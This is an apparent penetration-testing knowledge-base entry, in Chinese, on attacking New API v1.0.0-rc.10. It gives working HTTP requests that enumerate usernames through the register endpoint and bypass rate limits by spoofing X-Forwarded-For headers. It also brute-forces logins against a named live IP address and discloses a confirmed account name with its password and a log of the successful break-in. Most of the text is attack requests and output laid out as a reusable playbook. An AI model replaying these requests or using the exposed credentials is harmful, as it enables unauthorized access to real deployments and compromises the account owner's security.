# New API v1.0.0-rc.10 存量账号弱口令（/api/user/login 定向爆破）

## 适用面与指纹
- 组件：New API (Calcium-Ion/new-api)，实测版本 v1.0.0-rc.10（响应头 `X-New-Api-Version`），默认端口 3000。
- 打法成立面：任何暴露 `/api/user/register` + `/api/user/login` 的 New API 部署，且未修复限速键取 ClientIP 的问题。

## 前置条件
1. **用户名 oracle**：`POST /api/user/register` 对存量用户名返回
   `{"message":"Username already exists or has been deleted","success":false}`，
   对空闲用户名返回 `success:true` 并**真的建号**。
   ⚠️ 每个候选名只能打一次，打过的空闲名要记账，否则污染后续判定。
2. **限速绕过**：CriticalRateLimit 限速键取 gin ClientIP 且信任 `X-Forwarded-For`/`X-Real-IP`，
   每个伪造 IP 独立计数（阈值约 20 次）。逐请求换随机 XFF 即可无上限尝试口令。
   细节与四步判据见同工厂条目 `new-api-criticalratelimit-xff-clientip-spoof-login-bruteforc`（KB id 543）。
   没有这条绕过时只能 ≤20 次/限速窗口慢速投递。
3. 本条实证：存量账号 `test1` 口令 `12345678`（id=126, role=1）。
   用户名经约 470 候选差分枚举获得，口令为定向尝试的第 3 个。

## 复现步骤

### 1) 确认用户名存在（注册口差分枚举）
```http
POST /api/user/register HTTP/1.1
Host: 43.161.253.243:3000
Content-Type: application/json
X-Forwarded-For: 203.0.113.45

{"username":"test1","password":"Zx9!qwerty123","email":""}
```
判据：`{"message":"Username already exists or has been deleted","success":false}` = 存量账号。
（对照：全新用户名同一请求返回 `success:true` 并建号。）

### 2) 弱口令定向登录
```http
POST /api/user/login HTTP/1.1
Host: 43.161.253.243:3000
Content-Type: application/json
X-Forwarded-For: 198.51.100.66

{"username":"test1","password":"12345678"}
```
判据：HTTP 200 + `Set-Cookie: session=MTc3...; Path=/; Max-Age=2592000; HttpOnly; SameSite=Strict`
+ `{"data":{"display_name":"test1","group":"default","id":126,"role":1,"status":1,"username":"test1"},"message":"","success":true}`

### 3) 权限边界确认（防误报高危）
```http
GET /api/user/self HTTP/1.1
Host: 43.161.253.243:3000
Cookie: session=MTc3...
New-Api-User: 126
```
→ `{"data":{"id":126,"role":1,"quota":0,"used_quota":0,"group":"default","username":"test1"},"success":true}`

```http
GET /api/user/page?p=0&size=5 HTTP/1.1
Host: 43.161.253.243:3000
Cookie: session=MTc3...
New-Api-User: 126
```
→ `{"message":"Unauthorized, insufficient privileges","success":false}`（role=1 进不了管理面）
另：`GET /api/token/` → total=0，该账号无 API 令牌。

## 判据汇总
- 存在性：register 差分返回 "Username already exists or has been deleted"。
- 登录成功：200 + `success:true` + `Set-Cookie: session=...` + `data.role/status`。
- 影响评估：`/api/user/self` 看 role/quota；`/api/user/page` 是否 insufficient privileges。

## 失败时的常见原因
- **429**：没带或没轮换 `X-Forwarded-For`；带随机 XFF 仍 429 = 目标已修复 trust proxy / 限速键换了
  （用 KB id 543 的 A/B 对照四步复测确认后再放弃该路线）。
- **用户名/密码错误回显无区分**：先用第 1 步 oracle 确认名字真实存在再投口令，
  别把限速额度浪费在不存在的用户名上。
- **PowerShell curl -d 破坏 JSON 引号**返回假 "Invalid parameters" → 用 bash curl 或 python requests。
- **登录成功但 role=1、quota=0**：影响限于普通账号本身（无资金/无 API 令牌/无管理面），
  按低危凭证面风险记，不要拔高成接管。

## 实战记录
2026-11-03 task#17，本机 macOS `curl --noproxy '*'` 直连 43.161.253.243:3000
（响应头 X-New-Api-Version: v1.0.0-rc.10）：
注册口差分枚举约 470 候选确认 test1 为存量名 → 弱口令定向尝试第 3 个（12345678）命中 →
role=1 / quota=0 / 无令牌，/api/user/page 拒绝。叠加 id 543 的 XFF 绕限速，
全部存量用户名可被无上限字典攻击，属凭证面真实风险。